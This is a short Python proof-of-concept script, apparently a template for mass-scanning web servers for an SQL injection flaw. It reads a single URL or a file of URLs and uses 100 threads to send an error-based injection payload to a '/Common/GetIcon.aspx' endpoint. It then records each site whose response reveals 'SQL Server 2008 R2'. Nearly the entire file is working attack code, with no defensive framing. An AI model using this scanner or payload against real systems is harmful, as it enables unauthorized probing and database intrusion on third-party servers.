# poc 模板的写法
import argparse,sys,requests,json
import urllib3
import warnings
from multiprocessing.dummy import Pool # 多线程的库

# 禁用不安全请求警告
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

def main():
    # sqlmap 都需要通过命令行传递参数
    # 单个url和一个文件
    # 初始化
    parse = argparse.ArgumentParser(description="SQL注入")

    # 添加命令行参数
    parse.add_argument('-u','--url',dest='url',type=str,help='please input your link')
    parse.add_argument('-f','--file',dest='file',type=str,help='please input your file')

    # 实例化
    args = parse.parse_args()

    # 对用户输入的参数做判断 输入正确 url file 输入错误弹出提示
    if args.url and not args.file:
        poc(args.url)
    elif args.file and not args.url:
        # 多线程处理
        url_list = [] # 用于接收读取文件之后的url
        with open(args.file,'r',encoding='utf-8') as fp:
            for url in fp.readlines():
                url_list.append(url.strip())
        mp = Pool(100)
        mp.map(poc,url_list)
        mp.close
        mp.join
        
    else:
        print(f"Usage python {sys.argv[0]} -h")

def poc(target):
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Safari/537.36 Edg/141.0.0.0",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7"
    }
    payload = "/Common/GetIcon.aspx?FUID=-1%27+and+1=@@VERSION--"
    try:
        res1 = requests.get(url=target,headers=headers,verify=False,timeout=5)
        if res1.status_code == 200:
            #print(res1.status_code)
            res2 = requests.get(url=target+payload,headers=headers,verify=False,timeout=5)
            #print(res2.text)
            res2_content = res2.text
            #print(res2_content)
            if "SQL Server 2008 R2" in res2_content:
                print(f"[+]该{target}存在sql注入")
                # 写入到一个文件中
                with open('result2.txt','a',encoding='utf-8') as f:
                    f.write(f"[+++]该{target}存在sql注入"+"\n")
            else:
                print(f"[---]该{target}不存在sql注入")
    except:
        print(f"该{target}存在问题，请手工测试")
# 函数入口

if __name__ == "__main__":
    main()
